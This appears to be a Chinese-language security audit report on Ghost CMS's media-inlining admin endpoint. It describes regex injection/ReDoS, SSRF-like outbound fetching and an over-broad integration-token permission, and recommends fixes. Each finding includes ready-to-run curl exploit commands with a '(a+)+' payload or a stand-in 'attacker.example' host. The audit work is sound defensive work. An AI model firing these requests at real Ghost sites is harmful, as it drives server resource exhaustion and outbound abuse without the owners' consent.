# 接口审计报告

## 1. 审计入口
- 审计函数：`api.db.inlineMedia`
- 路由/URL：`POST /ghost/api/admin/db/media/inline`
- 文件位置：
  - [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):253
  - [ghost/core/core/server/api/endpoints/db.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/db.js):111
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `domains` | `frame.data.domains` | string[] | 是 | 控制要抓取并内联的外部域名前缀 |
| 查询参数 | `include=domains` | `frame.options.include` | string | 是 | 仅用于 API 层选项白名单 |
| 认证上下文 | session / admin token | `mw.authAdminApi` | cookie / Authorization | 是 | integration token 允许 `db POST` |
| 请求头 | Origin / Host / CORS 相关 | middleware | HTTP headers | 是 | 参与鉴权/跨域/跳转逻辑 |

## 3. 数据流分析

1. 路由在 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):253 定义，执行 `mw.authAdminApi -> http(api.db.inlineMedia)`。
2. `mw.authAdminApi` 鉴权链与其他后台接口一致。由于 `db: ['GET', 'POST']` 在 allowlist 中，integration token 可以访问本接口。
3. 控制器 [ghost/core/core/server/api/endpoints/db.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/db.js):111 定义 `inlineMedia`：
   - 权限方法标记为 `importContent`
   - options 白名单仅允许 `include=domains`
   - 直接将 `frame.data.domains` 传给 `mediaInliner.api.startMediaInliner(...)`
4. `startMediaInliner(domains)` 位于 [ghost/core/core/server/services/media-inliner/service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/media-inliner/service.js):26。
   - 若 `domains` 为空，使用默认列表
   - 否则将用户提供的 `domains` 原样放入 job data
   - 提交一个 `external-media-inliner` job
5. 实际 job 逻辑在 [ghost/core/core/server/services/media-inliner/external-media-inliner.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/media-inliner/external-media-inliner.js)：
   - 遍历所有 posts / tags / users / posts_meta
   - 对内容字段执行 `inlineContent(content, domains)` 或 `inlineFields(...)`
6. `inlineContent()` 在同文件 :162，对每个 `domain` 调用 `findMatches(content, domain)`。
7. `findMatches()` 在同文件 :147 将用户可控的 `domain` 直接拼入 `new RegExp(\`(${domain}.*?)(${srcTerminationSymbols})\`, 'igm')`，没有任何 `escapeRegExp` 处理。
8. 匹配到的 URL 会进入 `getRemoteMedia(src)`，该函数调用 [ghost/core/core/server/lib/request-external.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/lib/request-external.js) 封装的外部请求库，支持重定向并带有私网地址阻断。
9. 下载到的文件通过 `extractFileDataFromResponse()` 识别扩展名，再经 `storeMediaLocally()` 写入 images/media/files 存储，并回写内容模型。

## 4. 漏洞列表

### 漏洞 1: 用户可控 `domains` 直接拼接进正则表达式，存在正则注入与潜在 ReDoS
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `findMatches(content, domain)` 将外部输入 `domain` 直接拼进 `RegExp`，未做转义。攻击者可传入包含正则元字符的字符串，改变匹配语义；在大型文章内容上，还可能构造高回溯模式，触发 CPU 消耗型 ReDoS。
- 漏洞触发数据流：
  `POST /ghost/api/admin/db/media/inline` -> `frame.data.domains[]` -> `startMediaInliner(domains)` -> `inlineContent(content, domains)` -> `findMatches(content, domain)` -> `new RegExp(userControlledDomain...)`。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/db/media/inline HTTP/1.1
  Host: target
  Content-Type: application/json

  {
    "domains": ["(a+)+"]
  }
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -i -X POST 'https://target/ghost/api/admin/db/media/inline' \
    -H 'Authorization: Ghost TOKEN' \
    -H 'Content-Type: application/json' \
    --data '{"domains":["(a+)+"]}'
  ```
  若要验证高回溯效果，需要目标内容中存在较长可匹配字符串，并在受控环境观察 job CPU 占用。
- 影响：
  攻击者可改变匹配范围、错误捕获 URL，或在大体量内容上放大 CPU 消耗。
- 利用前提：
  需要后台权限或 integration token。
- 现有防护：
  无针对正则元字符的转义处理。
- 绕过/失败原因分析：
  不需要绕过；问题源于直接拼接正则。

### 漏洞 2: 可控域名触发批量外联抓取，存在 SSRF-like 外部请求滥用与资源消耗风险
- 结论：可能存在
- 漏洞等级：中
- 漏洞原理：
  用户可以指定任意 `domains`，系统会在所有文章和元数据字段中搜索匹配的外链并批量抓取。虽然 `request-external` 会阻止解析到私网 IP 的地址，但它仍允许访问任意公网主机，并会跟随重定向。这使得本接口可被用来驱动 Ghost 对攻击者控制的公网域名发起大量请求。
- 漏洞触发数据流：
  `frame.data.domains[]` -> `inlineContent/inlineFields` 匹配内容中的 URL -> `getRemoteMedia(src)` -> `request-external` 对外下载资源 -> 存储本地。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/db/media/inline HTTP/1.1
  Host: target
  Content-Type: application/json

  {
    "domains": ["https://attacker.example"]
  }
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -i -X POST 'https://target/ghost/api/admin/db/media/inline' \
    -H 'Authorization: Ghost TOKEN' \
    -H 'Content-Type: application/json' \
    --data '{"domains":["https://attacker.example"]}'
  ```
  然后在 `attacker.example` 观察来自 Ghost 实例的抓取请求。
- 影响：
  可用于诱导服务器访问攻击者控制的公网主机、下载大文件、产生带宽与存储消耗，或辅助外部基础设施探测。
- 利用前提：
  需要后台能力或 integration token；站点内容中需出现匹配域名的 URL。
- 现有防护：
  `request-external` 阻止私网地址与私网重定向，限制超时。
- 绕过/失败原因分析：
  该问题更像“受保护的 SSRF-like 能力”。私网访问面受限，但公网抓取与资源消耗面仍然存在。

### 漏洞 3: Integration token 允许调用该批量外联任务接口
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  由于 `db POST` 在 integration token allowlist 中，泄露的 integration token 可直接触发媒体内联任务。这类任务会遍历全库内容并发起外部下载，属于高影响运维动作，不应轻易暴露给较宽范围的集成凭证。
- 漏洞触发数据流：
  `Authorization: Ghost <integration token>` -> `mw.authAdminApi` -> `tokenPermissionCheck` 命中 `db POST` -> `api.db.inlineMedia` -> `jobsService.addJob(...)`。
- 漏洞触发 URL 参数构造：
  ```http
  POST /ghost/api/admin/db/media/inline HTTP/1.1
  Host: target
  Authorization: Ghost <integration-token>
  Content-Type: application/json
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -i -X POST 'https://target/ghost/api/admin/db/media/inline' \
    -H 'Authorization: Ghost INTEGRATION_TOKEN' \
    -H 'Content-Type: application/json' \
    --data '{"domains":["https://attacker.example"]}'
  ```
- 影响：
  可触发全库扫描、外部下载、内容改写与资源消耗。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  需要合法 token；私网 SSRF 被外部请求库抑制。
- 绕过/失败原因分析：
  这是权限暴露问题，不是绕过问题。

## 5. 待验证点
- 需要在真实大体量内容库上验证正则注入的 CPU 消耗上限。
- 需要评估 `request-external` 对特殊重定向链、IPv6 和大文件下载时的实际防护效果。
- 需要验证是否存在任务并发控制、速率限制或取消机制，避免重复提交产生放大效应。

## 6. 结论
这个接口不是传统文件上传面，但它是高风险“批量外联+内容重写”入口。当前最明确的问题是正则注入；其次是 integration token 可以触发全库外联任务，权限暴露较大。应优先修复 `findMatches()` 的输入转义，并收紧谁可以调用该接口。
